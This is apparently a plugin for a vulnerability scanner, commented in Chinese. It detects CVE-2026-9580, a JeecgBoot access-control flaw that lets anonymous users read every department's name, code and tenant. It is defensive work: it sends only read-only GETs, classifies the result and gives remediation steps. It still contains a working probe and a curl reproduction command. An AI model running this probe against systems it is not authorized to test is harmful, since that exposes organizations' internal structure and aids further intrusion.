# -*- coding: utf-8 -*-
"""CVE-2026-9580：JeecgBoot 登录部门接口越权（未授权读取组织架构）

漏洞
====
JeecgBoot ≤ 3.9.1 的 `LoginController.selectDepart`（GET /sys/selectDepart）
缺少权限注解，也不校验客户端注入的 orgCode/loginTenantId。匿名/普通用户即可读取
全部部门（部门名、编码、父级、租户），为后续越权与数据篡改提供组织架构地图。

安全边界
========
只发 GET 读取，不调用 PUT 分支、不修改任何用户/部门数据。
"""

from __future__ import annotations

import json

from common.models import STATUS_CONFIRMED, STATUS_SAFE, STATUS_UNKNOWN, ScanResult, UnknownReason
from core.http import join_url
from lib.colors import no, ok
from lib.output import emit
from plugins.base import PluginBase

CANDIDATE_PATHS = ("/sys/selectDepart", "/jeecg-boot/sys/selectDepart")
DEPART_KEYS = ("departName", "orgCode", "parentId", "departId", "id")
DENIED_HINTS = ("401", "403", "请登录", "未登录", "没有权限", "unauthorized", "forbidden", "token")


def _parse_json(text):
    try:
        return json.loads(text or "")
    except (ValueError, TypeError):
        return None


def _depart_items(resp):
    """提取 Result<List<SysDepart>> 的部门条目；形态不符返回 None"""
    if getattr(resp, "status_code", 0) != 200:
        return None
    body = _parse_json(getattr(resp, "text", ""))
    if body is None:
        return None
    # 兼容 Result 包装（result）与直接数组
    if isinstance(body, dict):
        code = body.get("code")
        if code not in (0, 200):
            return None
        data = body.get("result")
        if data is None:
            data = body.get("data")
        if data is None:
            # 少数版本直接返回 {departList: [...]}
            data = body.get("departList")
    elif isinstance(body, list):
        data = body
    else:
        return None
    if not isinstance(data, list):
        return None
    items = [x for x in data if isinstance(x, dict)]
    if items and any(any(k in x for k in DEPART_KEYS) for x in items):
        return items
    return None


def _is_denied(resp) -> bool:
    if getattr(resp, "status_code", 0) in (401, 403):
        return True
    text = (getattr(resp, "text", "") or "").lower()
    return any(h in text for h in DENIED_HINTS)


class JeecgSelectDepartUnauthPlugin(PluginBase):
    name = "JeecgBoot 登录部门越权"
    cve = "CVE-2026-9580"
    cve_published = "2026-05-26"
    source = "NVD"
    severity = "high"
    category = "vuln"
    affected_versions = "<=3.9.1"
    cvss_vector = "CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N"
    compliance = "等保2.0:8.1.3;OWASP:A01:2021"
    vuln_type = "auth"
    description = (
        "JeecgBoot <=3.9.1 的 /sys/selectDepart 缺少权限注解，匿名/普通用户可读取全部部门"
        "（部门名、编码、父级、租户），为越权与数据篡改提供组织架构"
    )
    fix = "升级 JeecgBoot 至 3.9.2+；/sys/selectDepart 增加鉴权并校验 orgCode/loginTenantId"
    fix_detail = (
        "【升级方案】升级 JeecgBoot 至 3.9.2 或更高版本（该版本为 selectDepart 补访问控制）\n"
        "【配置加固】sa-token/Shiro 拦截器禁止 /sys/selectDepart 匿名访问；\n"
        "  服务端对 orgCode / loginTenantId 重新校验，不信任客户端透传值\n"
        "【合规】OWASP A01:2021 失效的访问控制；等保 2.0 8.1.3"
    )
    reproduce = (
        "# 匿名读取部门列表（只读）：\n"
        'curl -i "http://target/sys/selectDepart" -H "Accept: application/json"\n'
        "# 预期（漏洞版）：HTTP 200 + Result<List<SysDepart>>，含 departName/orgCode/parentId\n"
        "# 预期（修复版）：401/403 或登录拦截页"
    )

    def verify(self, target, session):
        last_url = join_url(target, CANDIDATE_PATHS[0])
        got_response = False
        denied_seen = False
        errors = []

        for path in CANDIDATE_PATHS:
            url = join_url(target, path)
            last_url = url
            try:
                resp = session.get(url, headers={"Accept": "application/json"})
            except Exception as e:
                errors.append(f"{path}: {e}")
                continue
            got_response = True
            items = _depart_items(resp)
            if items:
                names = []
                for item in items:
                    value = item.get("departName") or item.get("orgCode")
                    if value and str(value) not in names:
                        names.append(str(value))
                emit(ok("存在 JeecgBoot 登录部门越权"))
                return ScanResult(
                    kind="vuln",
                    name=self.name,
                    severity=self.severity,
                    status=STATUS_CONFIRMED,
                    url=url,
                    evidence=(
                        f"匿名 GET {path} 返回 HTTP 200 + 部门列表（{len(items)} 条"
                        + (f"，样例：{'、'.join(names[:3])}" if names else "")
                        + "）"
                    ),
                    fix=self.fix,
                    extra={
                        "vuln_type": "auth",
                        "plugin_name": "jeecg_select_depart_unauth",
                        "cve": self.cve,
                        "count": len(items),
                    },
                )
            if _is_denied(resp):
                denied_seen = True

        if not got_response:
            emit(no("JeecgBoot 登录部门越权（网络异常）"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_UNKNOWN,
                url=last_url,
                evidence="候选路径均请求失败：" + "；".join(errors[:2]),
                unknown_reason=UnknownReason.UNREACHABLE.value,
            )
        if denied_seen:
            emit(no("不存在 JeecgBoot 登录部门越权"))
            return ScanResult(
                kind="info",
                name=self.name,
                status=STATUS_SAFE,
                url=last_url,
                evidence="selectDepart 返回 401/403 或登录拦截，未发现匿名可读的部门列表",
            )
        emit(no("JeecgBoot 登录部门越权（端点未暴露或返回非预期形态）"))
        return ScanResult(
            kind="info",
            name=self.name,
            status=STATUS_UNKNOWN,
            url=last_url,
            evidence="候选路径均未返回可识别的部门列表，也未出现明确鉴权拒绝，无法判定",
            unknown_reason=UnknownReason.ENDPOINT_ABSENT.value,
        )
